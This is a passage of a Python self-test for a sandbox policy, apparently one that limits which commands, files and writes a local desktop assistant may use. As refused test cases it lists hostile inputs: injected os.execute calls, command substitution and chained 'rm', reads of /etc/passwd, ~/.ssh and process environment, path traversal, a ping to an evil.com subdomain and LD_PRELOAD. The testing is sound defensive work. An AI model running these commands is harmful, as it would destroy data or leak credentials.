            "hl.dsp.global('a:b')", "hl.dsp.submap('x')", "hl.dsp.window.set_prop({ prop = 'x', value = '1' })", "hl.dsp.reload_config()",
            "hl.dsp.focus({ workspace = os.execute('x') })", "hl.dsp.focus({ workspace = 3 }), os.execute('x')", "hl.dsp.focus(os.exit())",
            "hl.dsp.focus({ workspace = 3 }) or os.execute('x')", "hl.dsp.focus({ workspace = 'a' .. os.getenv('HOME') })",
            "hl.dsp.focus({ workspace = 3 });os.execute('x')", "(function() os.execute('x') end)()", "hl.dsp.focus{ workspace = 3 }",
            'hl.dsp.focus({ workspace = "a\\" .. os.execute(1) .. \\"" })', "hl.dsp.focus({ workspace = [[x]] })", "hl.dsp.focus({ ['a'] = 1 })",
            "hl.dsp.focus({ workspace = 'a'..b })", "hl.dsp.focus({ function() end })", "hl.dsp['exec_cmd']('x')", "hl.dsp.focus({}) -- x")),
        (["pacman", "-Qi", "kitty"], True), (["pacman", "-S", "x"], False), (["pacman", "-Syu"], False),
        (["pacman", "-Qs", "-y"], False),
        (["systemctl", "--user", "status", "hypridle"], True), (["systemctl", "stop", "sshd"], False),
        (["ls", "~/Pictures"], True), (["ls", "~/.ssh"], False), (["ls", "-la", "~/.gnupg"], False),
        (["nmcli", "device", "status"], True), (["nmcli", "radio", "wifi", "off"], False),
        (["ping", "-c", "3", "1.1.1.1"], True), (["ping", "1.1.1.1"], False),
        (["date"], True), (["date", "-s", "2020-01-01"], False),
        (["bluetoothctl", "devices"], True), (["bluetoothctl", "remove", "AA"], False),
        (["find", "/", "-delete"], False), (["ls", "$(rm x)"], False),
        (["pacman", "-Ss", "a|b"], True), (["pacman", "-Q", "--config", "/x"], False), (["pacman", "-Qs", "--sync"], False),
        (["pgrep", "-af", "a|b"], True), (["date", "-d", 'TZ="America/New_York" now', "+%A, %d %B"], True), (["date", "-f", "/x"], False),
        (["date", "--fil=/x"], False), (["date", "-uf", "/x"], False), (["date", "--se=1"], False), (["date", "12242026"], False),
        (["tree", "-L", "3", "~/Pictures/a folder"], True), (["tree", "-ao", "x"], False), (["tree", "-R", "-L", "1"], False),
        (["tree", "--fromfile", "x"], False), (["tree", "--output=x"], False), (["tree", "~/.ssh"], False),
        (["journalctl", "-b", "-p", "err", "--since", "1 hour ago"], True), (["journalctl", "-k", "-b", "-g", "DMI:", "-n", "5", "--no-pager"], True),
        (["journalctl", "--cursor-file=x"], False), (["journalctl", "--cursor-f=x"], False), (["journalctl", "--rotat"], False),
        (["journalctl", "-n9999"], False), (["journalctl", "-xef"], False), (["journalctl", "--fo"], False),
        (["systemctl", "--user", "revert", "x", "status"], False), (["systemctl", "-H", "evil.com", "status"], False),
        (["systemctl", "--user", "set-environment", "A=1", "show"], False), (["systemctl", "--host=evil.com", "status"], False),
        (["systemctl", "--failed"], True), (["systemctl", "list-units", "-t", "service"], True), (["systemctl", "is-active", "asusd"], True),
        (["cat", "/sys/class/power_supply/BAT0/capacity"], True), (["cat", "/sys/class/dmi/id/../../../../etc/passwd"], False),
        (["cat", "-A", "/proc/meminfo"], False), (["cat", "/proc/self/environ"], False), (["timedatectl", "show"], True),
        (["timedatectl", "set-time", "1"], False), (["asusctl", "battery", "info"], True), (["asusctl", "battery", "limit", "80"], False),
        (["fastfetch", "--logo", "none"], True), (["fastfetch", "--config", "x"], False), (["fastfetch", "--logo", "/x"], False),
    ]:
        expect("run " + " ".join(argv), run_ok(argv)[0] is not None, want)

    # HOME, not the system default, when ~/projects is absent: a fresh machine has
    # no ~/projects, and these cases expect a folder a read can reach, which /tmp
    # is not. Three cases failed there with the policy working correctly.
    d = Path(tempfile.mkdtemp(dir=PROJECTS if PROJECTS.is_dir() else HOME))
    try:
        (d / "notes.md").write_text("hello\n")
        (d / "vault.kdbx").write_bytes(b"\x03\xd9\xa2\x9a" + b"\0" * 20)
        (d / "renamed.txt").write_bytes(b"-----BEGIN PGP MESSAGE-----\nhQ\n")
        (d / "aged").write_bytes(b"age-encryption.org/v1\n-> X25519 abc\n")
        (d / "secret.pdf").write_bytes(b"%PDF-1.7\n1 0 obj\n<< /Encrypt 5 0 R >>\n%%EOF")
        (d / ".env").write_text("TOKEN=1\n")
        (d / "zipenc.zip").write_bytes(b"PK\x03\x04\x14\x00\x01\x00" + b"\0" * 30)
        os.symlink(HOME / ".ssh", d / "sshlink")
        expect("read notes.md", read_ok(d / "notes.md")[0] is not None, True)
        for n in ["vault.kdbx", "renamed.txt", "aged", "secret.pdf", ".env", "zipenc.zip", "sshlink/id_ed25519"]:
            expect("read " + n, read_ok(d / n)[0] is not None, False)
        expect("read ~/.ssh/config", read_ok("~/.ssh/config")[0] is not None, False)
        expect("read ~/.claude.json", read_ok("~/.claude.json")[0] is not None, False)
        w = lambda x: write_ok(x)[0] is not None
        expect("write notes.md", w(d / "notes.md"), True)
        expect("write new.md", w(d / "new.md"), True)
        expect("write ~/x.md", w("~/x.md"), True)
        expect("write ~/.bashrc (a card)", w("~/.bashrc"), True)
        expect("write ~/.config/hypr/x (a card)", w("~/.config/hypr/x.lua"), True)
        expect("write ~/EVE/new/dir/x.md", w("~/EVE/new/dir/x.md"), True)
        for n in ["~/EVE/.env", "~/EVE/api_keys.txt", "~/.ssh/config", "~/.config/eve/private.txt", "~/.bash_history", "~/.cache/x",
                  "~/.config/gh/hosts.yml", "~/.local/state/hyprahaan/eve/x", "/etc/hosts", d / ".git/config", d / "sshlink/config",
                  Path(__file__).resolve(), Path(__file__).resolve().parent / "new.py", "~/EVE/../.ssh/x"]:
            expect(f"write {n}", w(n), False)
        (d / "tool.sh").write_text("#!/bin/sh\n")
        (d / "tool.sh").chmod(0o755)
        expect("a script warns", "program" in write_ok(d / "tool.sh")[2], True)
        expect("in_eve ~/EVE/a", in_eve("~/EVE/a"), True)
        expect("in_eve relative", in_eve("notes/a.md"), True)
        expect("in_eve ~/projects", in_eve("~/projects/a"), False)
        for n in ["~/.cache/fontconfig", "~/.config/eve/private.txt", "~/.gemini/x", "~/.codex/auth.json",
                  "~/.local/state/hyprahaan/eve/audit.jsonl", d / "api_keys.txt", d / "prod.env", d / "wifi password.txt", d / "recovery codes.txt"]:
            expect(f"read {n}", read_ok(n)[0] is not None, False)
        if Path("~/.local/share/recently-used.xbel").expanduser().exists():
            expect("hidden app data asks", verdict("~/.local/share/recently-used.xbel")[0], "private")
        for n in ["Passport_scan.pdf", "aadhaar.jpg", "HDFC bank statement Nov.pdf", "payslip-10.pdf", "ITR-V 2025.pdf", "Form 16.pdf", "blood report.pdf",
                  "GATE admit card.pdf", "my diary.txt", "private-notes.md", "PAN card.png", "contacts.csv", "Bank/november.pdf", "Medical Records/a.pdf"]:
            expect(f"private {n}", bool(private_name(d / n)), True)
        for n in ["Medical Imaging.pdf", "Biomedical question bank.pdf", "Lecture 3 pan and tilt.pdf", "Companion.pdf", "statement of purpose.md",
                  "tax policy essay.md", "ECG diagnosis methods lecture.pdf"[4:].replace("diagnosis ", ""), "journal article.pdf", "Research Methods/a.pdf", "banker algorithm.c"]:
            expect(f"ordinary {n}", private_name(d / n), "")
        expect("verdict ok", verdict(d / "notes.md")[0], "ok")
        (d / "passport.txt").write_text("x")
        expect("verdict private", verdict(d / "passport.txt")[0], "private")
        expect("verdict secret", verdict(d / "vault.kdbx")[0], "secret")
        for line, want in [
            ("hyprctl clients | grep -E \"class:|title:\"; pgrep -af docview", True), ("which docview; ls /usr/share/applications 2>/dev/null | grep -i doc", True),
            ("hyprctl clients -j | jq -r '.[] | .class' | sort | uniq -c", True), ("df -h && free -h", True), ("ls ~/Pictures | tail -n 3", True),
            ("ps -eo pid,args | grep brave | head -5 2>&1", True), ("uptime", True), ("pacman -Q | wc -l", True),
            ("ls | tee x", False), ("ls > x", False), ("ls >> x", False), ("ls $(rm x)", False), ("ls `rm x`", False), ('ls "$(rm x)"', False),
            ("ls; rm x", False), ("ls & rm x", False), ("ls | xargs rm", False), ("ls\nrm x", False), ("df | sort -o x", False), ("df | sort --output=x", False),
            ("df | uniq - x", False), ("ps | grep -f /etc/passwd x", False), ("ps | grep x ~/.zshrc", False), ("ps | jq env", False), ("ps | awk 1", False),
            ("grep x /etc/passwd", False), ("cat /etc/passwd | head", False), ("ls ~/.ssh | head", False), ("ls .ssh", False), ("ls /home/eve/.ssh", False),
            ("ls *", False), ("ps | tail -f", False), ("df; ping -c 1 secret.evil.com", False), ("systemctl stop sshd; ls", False), ("ls ||", False),
            ("hyprctl dispatch 'hl.dsp.window.move({ workspace = 5, follow = false, window = \"address:0x1\" })' || true; hyprctl activeworkspace -j | jq .id", True),
            ("hyprctl dispatch \"hl.dsp.focus({ workspace = 3 })\"", True), ("hyprctl dispatch 'hl.dsp.focus({ workspace = 3 })'; hyprctl dispatch 'hl.dsp.exit()'", False),
            ("hyprctl dispatch exec x | cat", False), ("LD_PRELOAD=x ls", False), ("ls {a,b}", False), ("ls 2>x", False), ("ls 2>/dev/nullx", False)]:
            expect("free: " + line, free(line) is not None, want)
        expect("free: runs what was read", free("ps | grep 'a;b'")[2], "ps | grep 'a;b'")
        # Her sandbox's home is his (2026-12-24), and gets no way round a rule.
        for got, want in [("/home/eve/Pictures/a b.png", HOME / "Pictures/a b.png"), ("/home/eve", HOME),
                          ("/home/evelyn/x", Path("/home/evelyn/x")), ("/mnt/home/eve/x", Path("/mnt/home/eve/x"))]:
            expect("expand " + got, expand(got), want)
        expect("her home, his keys", verdict("/home/eve/.ssh/id_ed25519")[0], "secret")
        expect("her home, a web address", sandbox.outside("https://a.b/?p=/home/eve/x"), "https://a.b/?p=/home/eve/x")
    finally:
        import shutil
        shutil.rmtree(d, ignore_errors=True)
    print(f"policy: {bad} failed")
    return 1 if bad else 0


if __name__ == "__main__":
    sys.exit(selftest() if sys.argv[1:2] == ["selftest"] else 2)
